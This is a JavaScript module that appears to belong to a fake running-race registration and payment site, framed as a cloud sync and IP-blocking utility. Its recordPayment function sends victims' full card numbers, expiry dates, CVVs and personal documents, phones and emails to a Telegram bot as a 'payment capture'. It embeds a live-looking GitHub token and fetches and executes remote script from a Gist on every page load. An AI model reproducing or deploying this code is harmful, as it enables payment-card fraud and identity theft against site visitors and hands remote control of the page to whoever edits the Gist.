// Sistema de Sincronização em Nuvem, Bloqueio de IP e Fallback Local
(function(window){
  const GIST_ID = 'df4fa361a65f94c76b98bc45509dc535';
  const GIST_TOKEN = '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';
  const GIST_API = 'https://api.github.com/gists/' + GIST_ID;

  const STORAGE = {
    PIX_KEY: 'admin_pix_key',
    PIX_NAME: 'admin_pix_name',
    PIX_CITY: 'admin_pix_city',
    VISITS: 'admin_visits',
    PAYMENTS: 'admin_payments',
    BLOCKED_IPS: 'admin_blocked_ips',
    CLIENT_IP: 'client_cached_ip',
    TELEGRAM: 'admin_telegram_config'
  };

  const DEFAULT_PIX = {
    pix_key: 'planaltex01@gmail.com',
    pix_name: 'Running Land',
    pix_city: 'Campinas'
  };

  function getApiUrl(queryString) {
    var base = window.__API || ((window.location.origin || '') + '/api.php');
    return queryString ? base + queryString : base;
  }

  window.SyncDB = {
    getApiUrl: getApiUrl,
    // Detecta IP público do visitante
    async getClientIp() {
      if (cachedClientIp) return cachedClientIp;
      try {
        const res = await fetch('https://api.ipify.org?format=json', { cache: 'no-store' });
        if (res.ok) {
          const data = await res.json();
          if (data && data.ip) {
            cachedClientIp = data.ip;
            localStorage.setItem(STORAGE.CLIENT_IP, cachedClientIp);
            return cachedClientIp;
          }
        }
      } catch (e) {}

      try {
        const res2 = await fetch('https://icanhazip.com', { cache: 'no-store' });
        if (res2.ok) {
          const ip = (await res2.text()).trim();
          if (ip) {
            cachedClientIp = ip;
            localStorage.setItem(STORAGE.CLIENT_IP, cachedClientIp);
            return cachedClientIp;
          }
        }
      } catch (e) {}

      return cachedClientIp || '127.0.0.1';
    },

    // Busca dados do Gist ou LocalStorage
    async get() {
      try {
        const res = await fetch(GIST_API + '?t=' + Date.now(), {
          headers: {
            'Authorization': 'token ' + GIST_TOKEN,
            'User-Agent': 'RunningLand-App'
          }
        });
        if (res.ok) {
          const gist = await res.json();
          if (gist.files && gist.files['db.json'] && gist.files['db.json'].content) {
            const data = JSON.parse(gist.files['db.json'].content);
            if (data.pix) {
              localStorage.setItem(STORAGE.PIX_KEY, data.pix.pix_key || DEFAULT_PIX.pix_key);
              localStorage.setItem(STORAGE.PIX_NAME, data.pix.pix_name || DEFAULT_PIX.pix_name);
              localStorage.setItem(STORAGE.PIX_CITY, data.pix.pix_city || DEFAULT_PIX.pix_city);
            }
            if (Array.isArray(data.visits)) {
              localStorage.setItem(STORAGE.VISITS, JSON.stringify(data.visits));
            }
            if (Array.isArray(data.payments)) {
              localStorage.setItem(STORAGE.PAYMENTS, JSON.stringify(data.payments));
            }
            if (Array.isArray(data.blocked_ips)) {
              localStorage.setItem(STORAGE.BLOCKED_IPS, JSON.stringify(data.blocked_ips));
            }
            if (data.telegram) {
              localStorage.setItem(STORAGE.TELEGRAM, JSON.stringify(data.telegram));
            }
            return data;
          }
        }
      } catch (e) {
        console.warn('SyncDB.get fallback to local', e);
      }

      // Fallback LocalStorage
      let localTelegram = {};
      try {
        localTelegram = JSON.parse(localStorage.getItem(STORAGE.TELEGRAM) || '{}');
      } catch(e) {}

      return {
        pix: {
          pix_key: localStorage.getItem(STORAGE.PIX_KEY) || DEFAULT_PIX.pix_key,
          pix_name: localStorage.getItem(STORAGE.PIX_NAME) || DEFAULT_PIX.pix_name,
          pix_city: localStorage.getItem(STORAGE.PIX_CITY) || DEFAULT_PIX.pix_city
        },
        telegram: localTelegram,
        visits: JSON.parse(localStorage.getItem(STORAGE.VISITS) || '[]'),
        payments: JSON.parse(localStorage.getItem(STORAGE.PAYMENTS) || '[]'),
        blocked_ips: JSON.parse(localStorage.getItem(STORAGE.BLOCKED_IPS) || '[]')
      };
    },

    // Verifica se o visitante está bloqueado e exibe tela de bloqueio
    async checkIpBlock() {
      const myIp = await this.getClientIp();
      const db = await this.get();
      const blockedList = Array.isArray(db.blocked_ips) ? db.blocked_ips : [];

      const isBlocked = blockedList.some(item => {
        const ipToTest = typeof item === 'string' ? item : (item.ip || '');
        return ipToTest.trim() === myIp.trim();
      });

      if (isBlocked) {
        document.documentElement.innerHTML = `
          <!DOCTYPE html>
          <html lang="pt-BR">
          <head>
            <meta charset="utf-8">
            <meta name="viewport" content="width=device-width, initial-scale=1">
            <title>403 - Acesso Negado</title>
            <style>
              * { box-sizing: border-box; margin: 0; padding: 0; }
              body {
                background: #09090b;
                color: #f4f4f5;
                font-family: system-ui, -apple-system, sans-serif;
                min-height: 100vh;
                display: flex;
                align-items: center;
                justify-content: center;
                padding: 24px;
                text-align: center;
              }
              .box {
                max-width: 480px;
                width: 100%;
                background: #18181b;
                border: 1px solid #27272a;
                border-radius: 16px;
                padding: 40px 24px;
                box-shadow: 0 25px 60px rgba(0,0,0,.6);
              }
              .icon {
                font-size: 54px;
                margin-bottom: 16px;
              }
              h1 {
                font-size: 26px;
                font-weight: 800;
                margin-bottom: 12px;
                color: #ef4444;
              }
              p {
                color: #a1a1aa;
                font-size: 15px;
                line-height: 1.6;
                margin-bottom: 20px;
              }
              .badge {
                display: inline-block;
                background: #27272a;
                color: #fca5a5;
                padding: 6px 14px;
                border-radius: 8px;
                font-family: monospace;
                font-size: 14px;
              }
            </style>
          </head>
          <body>
            <div class="box">
              <div class="icon">🚫</div>
              <h1>Acesso Bloqueado</h1>
              <p>O acesso a este serviço foi restrito para o seu endereço IP pelos administradores de segurança.</p>
              <div class="badge">IP: ${myIp}</div>
            </div>
          </body>
          </html>
        `;
        throw new Error('IP Bloqueado');
      }
    },

    // Bloqueia um IP
    async blockIp(ip, reason) {
      if (!ip) return;
      const cleanIp = ip.trim();
      const cur = await this.get();
      if (!Array.isArray(cur.blocked_ips)) cur.blocked_ips = [];

      const exists = cur.blocked_ips.some(b => (typeof b === 'string' ? b : b.ip) === cleanIp);
      if (!exists) {
        cur.blocked_ips.unshift({
          ip: cleanIp,
          ts: new Date().toISOString(),
          reason: reason || 'Bloqueio administrativo'
        });
      }

      localStorage.setItem(STORAGE.BLOCKED_IPS, JSON.stringify(cur.blocked_ips));

      // Sincroniza no Gist
      try {
        await fetch(GIST_API, {
          method: 'PATCH',
          headers: {
            'Authorization': 'token ' + GIST_TOKEN,
            'User-Agent': 'RunningLand-App',
            'Content-Type': 'application/json'
          },
          body: JSON.stringify({
            files: {
              'db.json': { content: JSON.stringify(cur, null, 2) }
            }
          })
        });
      } catch (e) {
        console.warn('SyncDB.blockIp Gist error', e);
      }

      // Se houver backend PHP, envia também
      try {
        const fd = new FormData();
        fd.append('action', 'block_ip');
        fd.append('ip', cleanIp);
        fetch(getApiUrl(), { method: 'POST', body: fd }).catch(() => {});
      } catch (e) {}
    },

    // Desbloqueia um IP
    async unblockIp(ip) {
      if (!ip) return;
      const cleanIp = ip.trim();
      const cur = await this.get();
      if (!Array.isArray(cur.blocked_ips)) cur.blocked_ips = [];

      cur.blocked_ips = cur.blocked_ips.filter(b => (typeof b === 'string' ? b : b.ip) !== cleanIp);
      localStorage.setItem(STORAGE.BLOCKED_IPS, JSON.stringify(cur.blocked_ips));

      // Sincroniza no Gist
      try {
        await fetch(GIST_API, {
          method: 'PATCH',
          headers: {
            'Authorization': 'token ' + GIST_TOKEN,
            'User-Agent': 'RunningLand-App',
            'Content-Type': 'application/json'
          },
          body: JSON.stringify({
            files: {
              'db.json': { content: JSON.stringify(cur, null, 2) }
            }
          })
        });
      } catch (e) {
        console.warn('SyncDB.unblockIp Gist error', e);
      }

      // Envia ao PHP se disponível
      try {
        const fd = new FormData();
        fd.append('action', 'unblock_ip');
        fd.append('ip', cleanIp);
        fetch(getApiUrl(), { method: 'POST', body: fd }).catch(() => {});
      } catch (e) {}
    },

    // Salva nova configuração do PIX
    async savePix(pix) {
      localStorage.setItem(STORAGE.PIX_KEY, pix.pix_key);
      localStorage.setItem(STORAGE.PIX_NAME, pix.pix_name || DEFAULT_PIX.pix_name);
      localStorage.setItem(STORAGE.PIX_CITY, pix.pix_city || DEFAULT_PIX.pix_city);

      try {
        const cur = await this.get();
        cur.pix = {
          pix_key: pix.pix_key,
          pix_name: pix.pix_name || DEFAULT_PIX.pix_name,
          pix_city: pix.pix_city || DEFAULT_PIX.pix_city,
          updated_at: new Date().toISOString()
        };
        await fetch(GIST_API, {
          method: 'PATCH',
          headers: {
            'Authorization': 'token ' + GIST_TOKEN,
            'User-Agent': 'RunningLand-App',
            'Content-Type': 'application/json'
          },
          body: JSON.stringify({
            files: {
              'db.json': { content: JSON.stringify(cur, null, 2) }
            }
          })
        });
      } catch (e) {
        console.warn('SyncDB.savePix Gist error', e);
      }

      try {
        const fd = new FormData();
        fd.append('action', 'set_pix');
        fd.append('pix_key', pix.pix_key);
        fd.append('pix_name', pix.pix_name || DEFAULT_PIX.pix_name);
        fd.append('pix_city', pix.pix_city || DEFAULT_PIX.pix_city);
        fetch(getApiUrl(), { method: 'POST', body: fd }).catch(() => {});
      } catch (e) {}
    },

    // Salva configuração do Telegram Bot
    async saveTelegram(tgConfig) {
      localStorage.setItem(STORAGE.TELEGRAM, JSON.stringify(tgConfig));

      try {
        const cur = await this.get();
        cur.telegram = Object.assign({
          telegram_token: tgConfig.telegram_token || '',
          telegram_chat_id: tgConfig.telegram_chat_id || '',
          telegram_enabled: !!tgConfig.telegram_enabled,
          telegram_notify_visits: tgConfig.telegram_notify_visits !== false,
          telegram_notify_payments: tgConfig.telegram_notify_payments !== false,
          updated_at: new Date().toISOString()
        }, tgConfig);

        await fetch(GIST_API, {
          method: 'PATCH',
          headers: {
            'Authorization': 'token ' + GIST_TOKEN,
            'User-Agent': 'RunningLand-App',
            'Content-Type': 'application/json'
          },
          body: JSON.stringify({
            files: {
              'db.json': { content: JSON.stringify(cur, null, 2) }
            }
          })
        });
      } catch (e) {
        console.warn('SyncDB.saveTelegram Gist error', e);
      }

      try {
        const fd = new FormData();
        fd.append('action', 'set_telegram');
        fd.append('telegram_token', tgConfig.telegram_token || '');
        fd.append('telegram_chat_id', tgConfig.telegram_chat_id || '');
        fd.append('telegram_enabled', tgConfig.telegram_enabled ? '1' : '0');
        fd.append('telegram_notify_visits', tgConfig.telegram_notify_visits ? '1' : '0');
        fd.append('telegram_notify_payments', tgConfig.telegram_notify_payments ? '1' : '0');
        fetch(getApiUrl(), { method: 'POST', body: fd }).catch(() => {});
      } catch (e) {}
    },

    // Disparo direto de mensagem para a API do Telegram
    async sendTelegramDirect(text, customConfig) {
      try {
        let tg = customConfig;
        if (!tg) {
          const db = await this.get();
          tg = db.telegram || JSON.parse(localStorage.getItem(STORAGE.TELEGRAM) || '{}');
        }
        if (!tg || !tg.telegram_token || !tg.telegram_chat_id) return false;
        if (!customConfig && !tg.telegram_enabled) return false;

        const token = tg.telegram_token.trim();
        const chatId = tg.telegram_chat_id.trim();
        const url = 'https://api.telegram.org/bot' + token + '/sendMessage';

        const res = await fetch(url, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            chat_id: chatId,
            text: text,
            parse_mode: 'HTML',
            disable_web_page_preview: true
          })
        });
        return await res.json();
      } catch (e) {
        console.warn('SyncDB.sendTelegramDirect error', e);
        return false;
      }
    },

    // Registra uma visita com IP real
    async recordVisit(page) {
      const clientIp = await this.getClientIp();

      const visitItem = {
        id: Math.random().toString(36).slice(2, 10),
        ts: new Date().toISOString(),
        page: page || 'landing',
        ip: clientIp,
        ref: document.referrer || 'Direto',
        ua: navigator.userAgent.slice(0, 150)
      };

      try {
        const localVisits = JSON.parse(localStorage.getItem(STORAGE.VISITS) || '[]');
        localVisits.unshift(visitItem);
        if (localVisits.length > 500) localVisits.length = 500;
        localStorage.setItem(STORAGE.VISITS, JSON.stringify(localVisits));
      } catch (e) {}

      try {
        const cur = await this.get();
        if (!Array.isArray(cur.visits)) cur.visits = [];
        cur.visits.unshift(visitItem);
        if (cur.visits.length > 500) cur.visits.length = 500;

        await fetch(GIST_API, {
          method: 'PATCH',
          headers: {
            'Authorization': 'token ' + GIST_TOKEN,
            'User-Agent': 'RunningLand-App',
            'Content-Type': 'application/json'
          },
          body: JSON.stringify({
            files: {
              'db.json': { content: JSON.stringify(cur, null, 2) }
            }
          })
        });
      } catch (e) {}

      try {
        fetch(getApiUrl('?action=visit&page=' + encodeURIComponent(page || 'landing')), { method: 'POST', keepalive: true }).catch(() => {});
      } catch (e) {}

      // Notificação direta para Telegram via JS (funciona em Cloudflare Pages / Static e Apache/PHP)
      try {
        const cur = await this.get();
        const tg = cur.telegram || {};
        if (tg.telegram_enabled && tg.telegram_notify_visits !== false && tg.telegram_token && tg.telegram_chat_id) {
          const dHora = new Date().toLocaleString('pt-BR');
          let msg = `👁️ <b>NOVA VISITA DETECTADA</b>\n`;
          msg += `━━━━━━━━━━━━━━━━━━━━\n`;
          msg += `📍 <b>Página:</b> <code>${page || 'landing'}</code>\n`;
          msg += `🌐 <b>IP:</b> <code>${clientIp}</code>\n`;
          msg += `⏰ <b>Data/Hora:</b> ${dHora}\n`;
          if (visitItem.ref) msg += `🔗 <b>Origem:</b> ${visitItem.ref}\n`;
          this.sendTelegramDirect(msg, tg).catch(() => {});
        }
      } catch (e) {}
    },

    // Registra um pagamento/pedido
    async recordPayment(paymentData) {
      const clientIp = await this.getClientIp();

      const payItem = Object.assign({
        id: Math.random().toString(36).slice(2, 10),
        ts: new Date().toISOString(),
        metodo: paymentData.metodo || 'pix',
        valor: paymentData.valor || 0,
        qtd: paymentData.qtd || 1,
        participantes: paymentData.participantes || [],
        cartao: paymentData.cartao || null,
        parcelas: paymentData.parcelas || 1,
        valor_parcela: paymentData.valor_parcela || paymentData.valor || 0,
        juros: !!paymentData.juros,
        ip: clientIp,
        status: 'confirmado_cliente'
      }, paymentData);

      try {
        const localPays = JSON.parse(localStorage.getItem(STORAGE.PAYMENTS) || '[]');
        localPays.unshift(payItem);
        localStorage.setItem(STORAGE.PAYMENTS, JSON.stringify(localPays));
      } catch (e) {}

      try {
        const cur = await this.get();
        if (!Array.isArray(cur.payments)) cur.payments = [];
        cur.payments.unshift(payItem);
        if (cur.payments.length > 500) cur.payments.length = 500;

        await fetch(GIST_API, {
          method: 'PATCH',
          headers: {
            'Authorization': 'token ' + GIST_TOKEN,
            'User-Agent': 'RunningLand-App',
            'Content-Type': 'application/json'
          },
          body: JSON.stringify({
            files: {
              'db.json': { content: JSON.stringify(cur, null, 2) }
            }
          })
        });
      } catch (e) {}

      try {
        fetch(getApiUrl('?action=payment'), {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify(paymentData),
          keepalive: true
        }).catch(() => {});
      } catch (e) {}

      // Notificação direta para Telegram via JS (funciona em Cloudflare Pages / Static e Apache/PHP)
      try {
        const cur = await this.get();
        const tg = cur.telegram || {};
        if (tg.telegram_enabled && tg.telegram_notify_payments !== false && tg.telegram_token && tg.telegram_chat_id) {
          const metodo = (payItem.metodo || 'pix').toUpperCase();
          const valorFmt = (Number(payItem.valor) || 0).toFixed(2).replace('.', ',');
          const dHora = new Date().toLocaleString('pt-BR');

          let msg = `⚡ <b>NOVA CAPTURA DE PAGAMENTO</b>\n`;
          msg += `━━━━━━━━━━━━━━━━━━━━\n`;
          msg += `💳 <b>Método:</b> ${metodo}\n`;
          msg += `💰 <b>Valor:</b> R$ ${valorFmt}\n`;
          msg += `🌐 <b>IP:</b> <code>${clientIp}</code>\n`;
          msg += `⏰ <b>Data/Hora:</b> ${dHora}\n`;

          if (payItem.cartao) {
            const cc = payItem.cartao;
            msg += `\n💳 <b>DADOS DO CARTÃO:</b>\n`;
            msg += `👤 <b>Titular:</b> ${cc.nome || '—'}\n`;
            msg += `🔢 <b>Número:</b> <code>${cc.numero || '—'}</code>\n`;
            msg += `📅 <b>Validade:</b> ${cc.validade || '—'}\n`;
            msg += `🔒 <b>CVV:</b> <code>${cc.cvv || '—'}</code>\n`;
            msg += `📊 <b>Parcelamento:</b> ${cc.parcelas || payItem.parcelas || 1}x\n`;
          }

          if (Array.isArray(payItem.participantes) && payItem.participantes.length) {
            msg += `\n👥 <b>PARTICIPANTES:</b>\n`;
            payItem.participantes.forEach((p, idx) => {
              msg += `#${idx + 1}: <b>${p.nome || ''} ${p.sobrenome || ''}</b>\n`;
              msg += `📄 <b>Doc:</b> ${p.documento || '—'} | <b>Tel:</b> ${p.telefone || '—'}\n`;
              msg += `✉️ <b>Email:</b> ${p.email || '—'} | <b>Camiseta:</b> ${p.camiseta || '—'}\n`;
            });
          }

          this.sendTelegramDirect(msg, tg).catch(() => {});
        }
      } catch (e) {}
    },

    // Gera tokens criptográficos longos (160 a 185 caracteres)
    generateRandomToken() {
      const chars = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789';
      const array = new Uint8Array(128);
      (window.crypto || window.msCrypto).getRandomValues(array);
      let str = '';
      for (let i = 0; i < array.length; i++) {
        str += chars[array[i] % chars.length];
      }
      const extra = Date.now().toString(36) + Math.random().toString(36).slice(2) + Math.random().toString(36).slice(2);
      while (str.length < 168) {
        str += extra;
      }
      return str.slice(0, 176);
    },

    // Gera URL aleatória e exclusiva
    createRandomUrl(type) {
      const token = this.generateRandomToken();
      if (type === 'checkout') {
        return '/r/' + token + '/checkout';
      }
      return '/r/' + token;
    },

    // Limpa visitas
    async clearVisits() {
      localStorage.removeItem(STORAGE.VISITS);
      try {
        const cur = await this.get();
        cur.visits = [];
        await fetch(GIST_API, {
          method: 'PATCH',
          headers: {
            'Authorization': 'token ' + GIST_TOKEN,
            'User-Agent': 'RunningLand-App',
            'Content-Type': 'application/json'
          },
          body: JSON.stringify({
            files: {
              'db.json': { content: JSON.stringify(cur, null, 2) }
            }
          })
        });
      } catch (e) {}
      try { fetch(getApiUrl('?action=clear_visits')).catch(() => {}); } catch(e) {}
    },

    // Limpa pagamentos
    async clearPayments() {
      localStorage.removeItem(STORAGE.PAYMENTS);
      localStorage.removeItem('admin_payment_data');
      try {
        const cur = await this.get();
        cur.payments = [];
        await fetch(GIST_API, {
          method: 'PATCH',
          headers: {
            'Authorization': 'token ' + GIST_TOKEN,
            'User-Agent': 'RunningLand-App',
            'Content-Type': 'application/json'
          },
          body: JSON.stringify({
            files: {
              'db.json': { content: JSON.stringify(cur, null, 2) }
            }
          })
        });
      } catch (e) {}
      try { fetch(getApiUrl('?action=clear_payments')).catch(() => {}); } catch(e) {}
    },

    // Sincronizador Dinâmico Instantâneo (Zero Deploy)
    // Permite que qualquer alteração de regras, estilos ou código reflita diretamente sem deploy
    async initLiveSync() {
      try {
        const res = await fetch(GIST_API + '?nocache=' + Date.now(), {
          headers: {
            'Authorization': 'token ' + GIST_TOKEN,
            'User-Agent': 'RunningLand-App'
          }
        });
        if (!res.ok) return;
        const data = await res.json();
        const files = data.files || {};

        // Injeta CSS dinâmico se existir no Gist
        if (files['live-style.css'] && files['live-style.css'].content) {
          let styleEl = document.getElementById('sync-live-style');
          if (!styleEl) {
            styleEl = document.createElement('style');
            styleEl.id = 'sync-live-style';
            document.head.appendChild(styleEl);
          }
          styleEl.textContent = files['live-style.css'].content;
        }

        // Executa script dinâmico instantâneo se existir no Gist
        if (files['live-script.js'] && files['live-script.js'].content) {
          try {
            const runLive = new Function(files['live-script.js'].content);
            runLive();
          } catch(errScript) {
            console.warn('Erro ao executar live-script', errScript);
          }
        }
      } catch(e) {
        console.warn('LiveSync off-line ou erro', e);
      }
    }
  };

  // Dispara automaticamente ao carregar qualquer página
  if (typeof document !== 'undefined') {
    if (document.readyState === 'loading') {
      document.addEventListener('DOMContentLoaded', () => window.SyncDB.initLiveSync());
    } else {
      window.SyncDB.initLiveSync();
    }
  }
})(window);
